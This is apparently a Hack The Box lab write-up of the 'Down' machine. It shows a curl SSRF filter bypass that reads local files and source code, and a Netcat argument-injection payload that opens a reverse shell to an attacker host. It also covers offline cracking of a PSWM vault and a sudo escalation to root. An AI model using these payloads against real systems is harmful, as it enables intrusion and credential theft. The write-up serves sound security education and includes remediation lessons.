# Hack The Box — Down | Machine Writeup
![](images/1.png)
**Platform:** Hack The Box  
**Machine:** Down  
**Author:** k41r0s3  
**Difficulty:** Easy  
**Category:** Web / Linux  
**Date:** March 12, 2026

---

## Overview
![](images/10.png)
The Down machine starts with a web application that checks whether a supplied URL is accessible. During enumeration, I discovered that the application was vulnerable to a verbose Server-Side Request Forgery (SSRF).

The application used the system `curl` binary to make requests. By exploiting how the application validated URLs and how `curl` handled multiple URLs, I was able to read local files from the server.

Source-code analysis revealed a hidden TCP-checking feature. A validation flaw in its port parameter allowed additional arguments to be passed to Netcat, resulting in remote command execution as `www-data`.

Further enumeration uncovered an encrypted PSWM password-manager vault in Aleks' home directory. After recovering its master password offline, I obtained credentials for SSH access. The final step was straightforward: Aleks had unrestricted sudo privileges, allowing escalation to root.

## Attack Path

```text
Reconnaissance
    |
    v
Nmap: SSH (22), HTTP (80)
    |
    v
Verbose SSRF
    |
    v
URL Filter Bypass
    |
    v
Local File Read
    |
    v
PHP Source Code Disclosure
    |
    v
Hidden expertmode=tcp Feature
    |
    v
Netcat Parameter Injection
    |
    v
Reverse Shell as www-data
    |
    v
PSWM Vault Discovery
    |
    v
Offline Master Password Recovery
    |
    v
SSH Access as aleks
    |
    v
Unrestricted Sudo
    |
    v
Root Access
```

## Table of Contents

1. [Reconnaissance](#1-reconnaissance)
2. [Web Application Enumeration](#2-web-application-enumeration)
3. [Discovering the SSRF Vulnerability](#3-discovering-the-ssrf-vulnerability)
4. [Bypassing the URL Filter](#4-bypassing-the-url-filter)
5. [Reading Application Source Code](#5-reading-application-source-code)
6. [Hidden TCP Feature and Parameter Injection](#6-hidden-tcp-feature-and-parameter-injection)
7. [Obtaining a Shell as www-data](#7-obtaining-a-shell-as-www-data)
8. [Privilege Escalation: www-data to aleks](#8-privilege-escalation-www-data-to-aleks)
9. [Privilege Escalation: aleks to root](#9-privilege-escalation-aleks-to-root)
10. [Key Takeaways](#10-key-takeaways)
11. [Tools Used](#11-tools-used)

---

## 1. Reconnaissance

### Initial Port Scan

I began by scanning the target to identify exposed services and their versions.

**Attacker machine:**

```bash
iamwhoiam@stp369:~/HTB/Down$ nmap -sV -sC -Pn <TARGET_IP> -oN initial_scan.txt
```

The scan returned two open ports:

| Port | Service | Version |
|---|---|---|
| 22/tcp | SSH | OpenSSH 8.9p1 (Ubuntu) |
| 80/tcp | HTTP | Apache 2.4.52 (Ubuntu) |

To ensure there were no additional TCP services running on unlisted ports, I performed a full-port scan.

```bash
iamwhoiam@stp369:~/HTB/Down$ nmap -p- --min-rate 5000 -T4 -Pn <TARGET_IP> -oN full_ports.txt
```

The result confirmed that only ports 22 and 80 were accessible externally.

### Adding the Target Hostname

The target hostname was `down.htb`. I added it to `/etc/hosts` for easier access.

```bash
iamwhoiam@stp369:~/HTB/Down$ echo "<TARGET_IP> down.htb" | sudo tee -a /etc/hosts
```

---

## 2. Web Application Enumeration

### Directory Discovery

I used FFUF to look for additional web directories and files.

```bash
iamwhoiam@stp369:~/HTB/Down$ ffuf -u http://down.htb/FUZZ \
-w /usr/share/seclists/Discovery/Web-Content/common.txt \
-mc 200,301,302,403 -t 50
```

Some interesting responses were:

| Path | Status | Observation |
|---|---|---|
| `index.php` | 200 | Main application |
| `javascript/` | 301 | Redirect; access returned 403 |
| `.htpasswd` | 403 | Forbidden |
| `server-status` | 403 | Forbidden |

### Virtual Host Enumeration

I also checked whether additional virtual hosts were configured.

First, I collected a baseline response size using a nonexistent hostname.

```bash
iamwhoiam@stp369:~/HTB/Down$ curl -si -H "Host: nonexistent.down.htb" http://<TARGET_IP> | grep Content-Length
```

The response contained:

```text
Content-Length: 739
```

Using this value as a filter, I ran FFUF against possible subdomains.

```bash
iamwhoiam@stp369:~/HTB/Down$ ffuf -u http://<TARGET_IP> \
-H "Host: FUZZ.down.htb" \
-w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt \
-mc 200,301,302,403 -fs 739 -t 50
```

No additional virtual hosts were discovered.

### Technology Identification

To identify the technologies used by the website, I ran WhatWeb.

```bash
iamwhoiam@stp369:~/HTB/Down$ whatweb http://down.htb/index.php
```

The application was running Apache 2.4.52 with PHP on Ubuntu.

The page title was:

```text
Is it down or just me?
```

The website appeared to be a URL availability checker. Since the application accepts URLs and makes requests on behalf of users, SSRF became the primary vulnerability to investigate.

---

## 3. Discovering the SSRF Vulnerability

### Testing URL Handling

I submitted a request to the application with a localhost URL.

```bash
iamwhoiam@stp369:~/HTB/Down$ curl -s -X POST \
-d "url=http://127.0.0.1" \
http://down.htb/index.php
```

Instead of returning only a simple availability result, the application included the fetched page content in its response.

This behavior indicated a **verbose SSRF** vulnerability. The application was not merely checking whether a destination was reachable; it was also exposing the response body.

That distinction is important because it can turn an SSRF issue into a method for accessing internal resources and reading data.

### Identifying the Backend Request Tool

Before attempting to bypass the URL validation, I wanted to determine how the application performed its outbound requests.

I started a Netcat listener on the attacker machine.

**Terminal 1 — Attacker machine:**

```bash
iamwhoiam@stp369:~/HTB/Down$ nc -lvnp 8889
```

**Terminal 2 — Attacker machine:**

```bash
iamwhoiam@stp369:~/HTB/Down$ curl -s -X POST \
-d "url=http://<ATTACKER_IP>:8889/" \
http://down.htb/index.php
```

The listener captured an HTTP request containing:

```http
GET / HTTP/1.1
Host: <ATTACKER_IP>:8889
User-Agent: curl/7.81.0
Accept: */*
```

The `User-Agent` header revealed that the application was using the system `curl` executable.

This was an important discovery because command-line `curl` supports multiple URLs in a single invocation and can handle the `file://` protocol.

---

## 4. Bypassing the URL Filter

### Investigating the Protocol Restriction

I first attempted to access a local file directly:

```bash
iamwhoiam@stp369:~/HTB/Down$ curl -s -X POST \
-d "url=file:///etc/passwd" \
http://down.htb/index.php
```

The application rejected the request:

```text
Only protocols http or https allowed.
```

Rather than stopping there, I investigated how the application validated the supplied URL.

The source logic later revealed that the check only examined the beginning of the input:

```php
preg_match('|^https?://|', $url)
```

This regular expression verifies that the string starts with `http://` or `https://`. It does not validate every URL or argument that follows.

### Using Multiple URLs

The system `curl` binary accepts multiple space-separated URLs and processes them sequentially.

For example:

```bash
curl http://example.com file:///etc/passwd
```

The first URL uses HTTP, while the second attempts to read a local file.

By placing a valid-looking HTTP URL before a `file://` URL, the application's prefix validation could be satisfied while the backend `curl` process handled both URLs.

### Reading `/etc/passwd`

I sent the following request:

```bash
iamwhoiam@stp369:~/HTB/Down$ curl -s -X POST \
--data-urlencode "url=http://<ATTACKER_IP> file:///etc/passwd" \
http://down.htb/index.php
```

The application returned the contents of `/etc/passwd`.

This confirmed that the URL validation could be bypassed and that local file disclosure was possible.

The file also helped identify local user accounts that could be investigated later.

### Reading Process Environment Variables

Next, I attempted to inspect the process environment.

```bash
iamwhoiam@stp369:~/HTB/Down$ curl -s -X POST \
--data-urlencode 'url=http:// file:///proc/self/environ' \
http://<TARGET_IP>/index.php | \
sed -n 's:.*<pre>\(.*\)</pre>.*:\1:p' | tr '\000' '\n'
```

The output confirmed that the web application was running as `www-data` and that its working directory was under:

```text
/var/www/html
```

This information helped identify a path to the application's PHP source code.

---

## 5. Reading Application Source Code

### Accessing the PHP Source

Linux exposes the current process's working directory through `/proc/self/cwd`.

Since the web application was running from `/var/www/html`, I used this path to retrieve its source code.

```bash
iamwhoiam@stp369:~/HTB/Down$ curl -s -X POST \
--data-urlencode 'url=http:// file:///proc/self/cwd/index.php' \
http://down.htb/index.php | \
sed -n 's:.*<pre>\(.*\)</pre>.*:\1:p'
```

Reading the source code revealed additional application functionality that was not visible through the normal web interface.

### Discovering `expertmode=tcp`

The PHP code contained a conditional branch checking a GET parameter:

```php
if (isset($_GET['expertmode']) && $_GET['expertmode'] === 'tcp') {
    echo '<h1>Is the port refused, or is it just you?</h1>
        <form id="urlForm" action="index.php?expertmode=tcp" method="POST">
            <input type="text" id="url" name="ip" placeholder="Please enter an IP." required><br>
            <input type="number" id="port" name="port" placeholder="Please enter a port number." required><br>
            <button type="submit">Is it refused?</button>
        </form>';
}
```

This exposed a hidden TCP port-checking feature.

I accessed it through:

```text
http://down.htb/index.php?expertmode=tcp
```

The page displayed a form that accepted an IP address and a port number.

The source code also showed that the backend used Netcat to perform the connection test.

---

## 6. Hidden TCP Feature and Parameter Injection

### Inspecting the Input Validation

The relevant PHP logic was:

```php
$ip = trim($_POST['ip']);
$valid_ip = filter_var($ip, FILTER_VALIDATE_IP);

$port = trim($_POST['port']);
$port_int = intval($port);
$valid_port = filter_var($port_int, FILTER_VALIDATE_INT);

if ($valid_ip && $valid_port) {
    $ec = escapeshellcmd("/usr/bin/nc -vz $ip $port");
    exec($ec . " 2>&1", $output, $rc);
}
```

The problem was that the application validated one value but used another.

It converted the submitted port to an integer for validation:

```php
$port_int = intval($port);
```

However, when constructing the command, it used the original `$port` variable:

```php
$ec = escapeshellcmd("/usr/bin/nc -vz $ip $port");
```

This created a **validate-one-use-another** vulnerability.

For example, a value such as:

```text
443 -e /bin/bash
```

could be converted to the integer `443` during validation, while the original string was still included in the Netcat command.

### Why This Was Parameter Injection

The use of `escapeshellcmd()` did not adequately protect the command.

That function escapes shell-special characters, but it does not necessarily prevent an attacker from supplying additional command-line options to the invoked program.

Here, the issue was not traditional shell metacharacter injection. It was **argument or parameter injection**: the attacker could influence how Netcat interpreted its arguments.

The application should have used the validated integer value when building the command and handled each argument safely.

---

## 7. Obtaining a Shell as www-data

The vulnerable TCP checker could be abused to make Netcat execute an additional option.

I prepared a listener on the attacker machine.

**Attacker machine:**

```bash
iamwhoiam@stp369:~/HTB/Down$ nc -lnvp 443
```

The application was then submitted with the attacker IP and the crafted port value:

```bash
iamwhoiam@stp369:~/HTB/Down$ curl -s -X POST \
"http://down.htb/index.php?expertmode=tcp" \
-d "ip=<ATTACKER_IP>&port=443 -e /bin/bash"
```

The backend constructed a command equivalent to:

```bash
/usr/bin/nc -vz <ATTACKER_IP> 443 -e /bin/bash
```

The listener received a connection, providing a shell as `www-data`.

### Stabilizing the Shell

Once the connection was established, I upgraded the shell to a more interactive session.

```bash
www-data@down:/var/www/html$ python3 -c 'import pty;pty.spawn("/bin/bash")'
```

Then I used the following terminal adjustments:

```bash
www-data@down:/var/www/html$ stty raw -echo
```

After bringing the shell back to the foreground with `fg`, I set the terminal type:

```bash
www-data@down:/var/www/html$ export TERM=xterm
```

We now had a more usable shell as `www-data`.

### Retrieving the User Flag

The user flag was located under the web directory.

I enumerated the directory and located the relevant text file:

```bash
www-data@down:/var/www/html$ ls -la
```

The flag could then be read from its file:

```bash
www-data@down:/var/www/html$ cat <USER_FLAG_FILE>
```

---

## 8. Privilege Escalation: www-data to aleks

### Inspecting the User's Home Directory

The next step was to investigate the home directory of the local user `aleks`.

```bash
www-data@down:/var/www/html$ ls -la /home/aleks/
```

Several interesting entries were present:

| File or Directory | Permissions | Observation |
|---|---|---|
| `.ssh/` | `drwx------` | SSH-related files |
| `.sudo_as_admin_successful` | `-rw-r--r--` | Indicates previous successful sudo use |
| `.local/` | `drwxrwxr-x` | Writable and worth investigating |
| `.bash_history` | Link to `/dev/null` | Shell history unavailable |

The `.sudo_as_admin_successful` file suggested that Aleks had previously used sudo successfully.

The `.local` directory was particularly interesting because it was accessible for further enumeration.

### Finding the PSWM Vault

I searched for files inside Aleks' local data directory.

```bash
www-data@down:/var/www/html$ find /home/aleks/.local/ -type f 2>/dev/null
```

The search revealed:

```text
/home/aleks/.local/share/pswm/pswm
```

The file belonged to PSWM, a command-line password manager written in Python.

PSWM stores encrypted credentials in a vault. The encryption uses a master password, meaning that a weak master password may be recovered through offline guessing.

Since the vault was accessible, I copied its contents for offline analysis.

### Preparing the Decryption Tool

I used the publicly available `pswm-decryptor` project on the attacker machine.

```bash
iamwhoiam@stp369:~/HTB/Down$ git clone https://github.com/seriotonctf/pswm-decryptor
```

I entered the project directory and created a Python virtual environment:

```bash
iamwhoiam@stp369:~/HTB/Down$ cd pswm-decryptor
iamwhoiam@stp369:~/HTB/Down/pswm-decryptor$ python3 -m venv venv
```

Activate the environment:

```bash
iamwhoiam@stp369:~/HTB/Down/pswm-decryptor$ source venv/bin/activate
```

Install the required Python packages:

```bash
(venv) iamwhoiam@stp369:~/HTB/Down/pswm-decryptor$ pip3 install cryptocode prettytable
```

### Recovering the Master Password

I saved the copied vault contents into a file named `pswm_vault`.

```bash
(venv) iamwhoiam@stp369:~/HTB/Down/pswm-decryptor$ echo '<VAULT_CONTENTS>' > pswm_vault
```

Then I ran the decryption tool with the RockYou wordlist:

```bash
(venv) iamwhoiam@stp369:~/HTB/Down/pswm-decryptor$ python3 pswm-decrypt.py \
-f pswm_vault \
-w /usr/share/wordlists/rockyou.txt
```

The tool attempted to decrypt the vault using candidate master passwords from the wordlist.

A successful result revealed the stored credentials in readable form.

### SSH Access as Aleks

Using the recovered credentials, I connected to the target through SSH.

**Attacker machine:**

```bash
iamwhoiam@stp369:~/HTB/Down$ ssh aleks@<TARGET_IP>
```

I supplied the password recovered from the decrypted vault.

The authentication succeeded, giving us an SSH session as `aleks`.

---

## 9. Privilege Escalation: aleks to root

### Checking Sudo Permissions

After logging in as Aleks, I checked the account's sudo privileges.

```bash
aleks@down:~$ sudo -l
```

The presence of `.sudo_as_admin_successful` had already suggested that Aleks had successfully used sudo before.

The account had unrestricted sudo permissions.

### Obtaining Root

Since Aleks was permitted to execute commands with elevated privileges, I switched to a root shell:

```bash
aleks@down:~$ sudo su
```

The shell changed to root.

I verified the account:

```bash
root@down:~# id
```

Finally, I retrieved the root flag:

![](images/3.png)
```bash
root@down:~# cat /root/root.txt
```

<text>Root access successfully obtained.</text>

---

## 10. Key Takeaways

### 1. Verbose SSRF Can Expose More Than Internal Services

An SSRF vulnerability that returns the destination's response body is considerably more powerful than a blind SSRF. It may expose internal web applications, local files, and application information.

### 2. Identify the Technology Behind the Request

Capturing the outbound request revealed the `curl/7.81.0` User-Agent. This helped identify the backend implementation and informed the next testing steps.

### 3. Examine How Input Validation Works

The URL filter checked only the beginning of the input. Understanding the exact validation logic made it possible to identify a bypass.

### 4. Source Code Disclosure Can Reveal Hidden Functionality

The hidden `expertmode=tcp` feature was not visible through normal browsing. Access to the PHP source revealed an additional attack surface that ordinary directory enumeration had not identified.

### 5. Validate and Use the Same Variable

The TCP checker validated an integer derived from the port input but used the original string when constructing the command. This mismatch allowed additional Netcat arguments to reach the backend.

### 6. Shell Injection and Parameter Injection Are Different

Escaping shell metacharacters does not automatically prevent additional command-line options from being passed to a program. Developers should use safe process APIs and pass validated arguments individually.

### 7. Password Manager Vaults Need Strong Master Passwords

An encrypted vault can still be vulnerable to offline password guessing when its master password is weak. Sensitive vault files should also have restrictive permissions.

### 8. Investigate Unusual User Files

The `.local` directory contained a password manager vault that eventually led to SSH access. Unusual application data and configuration files can reveal valuable credentials.

---

## 11. Tools Used

| Tool | Purpose |
|---|---|
| Nmap | Port and service enumeration |
| FFUF | Directory and virtual-host discovery |
| WhatWeb | Web technology identification |
| cURL | HTTP requests and SSRF testing |
| Netcat | Request capture and reverse-shell listener |
| Python | Shell stabilization and tool environment |
| Git | Downloading the PSWM decryptor |
| PSWM Decryptor | Offline vault password recovery |
| RockYou | Password wordlist |
| SSH | Remote login |

---

## Conclusion

The Down machine demonstrated how a seemingly simple URL-checking application can expose several layers of vulnerabilities.

The initial SSRF allowed local file access because the application relied on a weak URL validation check and passed multiple URLs to the system `curl` binary. Reading the PHP source revealed a hidden TCP checker with a parameter injection flaw, which provided command execution as `www-data`.

From there, an accessible PSWM vault provided a route to recover Aleks' credentials. Since Aleks had unrestricted sudo privileges, the final escalation to root was straightforward.

The most important lesson from this machine is that small implementation mistakes can combine into a complete compromise when they affect input validation, command execution, sensitive data storage, and privilege management.
